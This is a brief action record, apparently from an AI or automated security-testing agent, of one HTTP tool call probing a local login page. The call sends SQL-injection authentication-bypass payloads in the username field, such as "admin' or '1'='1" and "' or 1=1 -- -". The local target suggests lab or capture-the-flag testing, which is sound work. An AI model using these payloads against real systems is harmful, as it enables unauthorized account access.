# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"content-type":"application/x-www-form-urlencoded","form":{"password":"{{params(p)}}","username":"{{params(u)}}"},"fuzztag":true,"max-body-size":1200,"max-requests":8,"method":"POST","timeout":10,"url":"http://127.0.0.1:32999/index.php","variables":{"p":["wrongpass","x","x","x","x","x","{{=a=}}","x"],"u":["admin","admin' -- -","admin'#","admin' or '1'='1","admin' or 1=1 -- -","' or 1=1 -- -","admin","admin"]}},"identifier":"login_bypass_probe"}
```

